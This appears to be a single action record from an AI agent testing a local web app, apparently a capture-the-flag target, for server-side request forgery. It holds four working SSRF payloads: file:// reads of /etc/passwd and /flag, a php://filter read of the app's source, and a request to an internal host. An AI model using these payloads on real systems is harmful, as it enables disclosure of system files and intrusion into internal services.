# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ssrf_file_passwd","params":{"form":{"url":"file:///etc/passwd"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"测试 file:// 本地文件读取","tool_name":"do_http_request"},{"identifier":"ssrf_file_flag","params":{"form":{"url":"file:///flag"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"尝试直读根目录 flag 文件","tool_name":"do_http_request"},{"identifier":"ssrf_php_filter_src","params":{"form":{"url":"php://filter/convert.base64-encode/resource=/var/www/html/sku_url.php"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"尝试 php filter 读 sku_url.php 源码","tool_name":"do_http_request"},{"identifier":"ssrf_skumodel_host","params":{"form":{"url":"http://skumodel:4455/sku_transfer?search=TRF"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"用内部主机名访问并测试 search 查询参数","tool_name":"do_http_request"}],"identifier":"ssrf_scheme_tests"}
```

